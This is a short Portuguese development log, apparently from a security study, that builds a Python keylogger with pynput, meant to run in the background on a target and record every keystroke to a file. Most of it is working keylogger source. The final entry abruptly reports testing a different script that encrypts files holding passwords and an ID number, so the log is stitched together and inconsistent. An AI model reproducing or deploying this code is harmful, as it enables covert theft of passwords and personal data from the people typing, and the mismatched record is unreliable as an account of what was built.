## [03/12 - 16:21] - Criando ambiente de testes e definindo obejtivo
- Foi criado em uma pasta separada `Keylogger` para garantir isolamento
- No alvo, o script vai sempre rodar em segundo plano e registrar toda tecla pressionada em um arquivo .txt

## [03/12 - 22:00] - Criando o script
- Bibliotecas usadas: pynput
* Definição das teclas ignoradas:
```python
IGNORED_KEYS = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.shift_l,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.alt_l,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.cmd_l,
}
```

- Execução principal:
*Caso teclas normais (letras, números e simbolos)
```python
def on_press(key):
    try:
        #caso tecla normal(letra numeros e simbolos)
        with open("keylog.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
```
*Tratando teclas especiais
```python
    except AttributeError:
        with open("keylog.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORED_KEYS:
                pass
            else:
                f.write(f"[{key}]")
```

*Mantém o código rodando:
```python
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()
```


## [04/12 - 14:35] - Rodando os testes
Depois de ajustes no código e instalação do pacote `cryptography`, o script executou com sucesso, criptografando ambos os arquivos `.txt` na pasta `test_files`.

**senhas.txt** — antes do script:
```
senha1: Salamaleykum_3503
senha2: Estoycomfome270103@
```

**senhas.txt** — após o script:
```
gAAAAABrEvwU1kKfUx7ZUGKErz0qTHgH14kqn0AZ9AD33z9GLEK_dyEpE1_iKChcANG2abC0QGJN7Dta1-M0YTV8Dk4ANVXb2g7A_XnWmzYaA5nsPHSnEDp5tDQhmZU1UI6BZmb3-w9q-OpD5uVmnurycB5Sxq9wVw==
```

**topsecrets.txt** — antes do script
```
Jucelino Wolfgang Asmodeus
168.054.973-33
```

**topsecrets.txt** — após do script
```
gAAAAABrEvwU6QKwGfScjcw4oJkQmrToBL0uifyer-whpQwiSpRj6nBlAeB1ITak-ylJMSNU_Qv7Y8FrvAnZzOdXgJB6vLGiUzW9nCSS8hhjkI9YYCX4reM1lBEr79Q1PtaYNMF-XJ7H
```
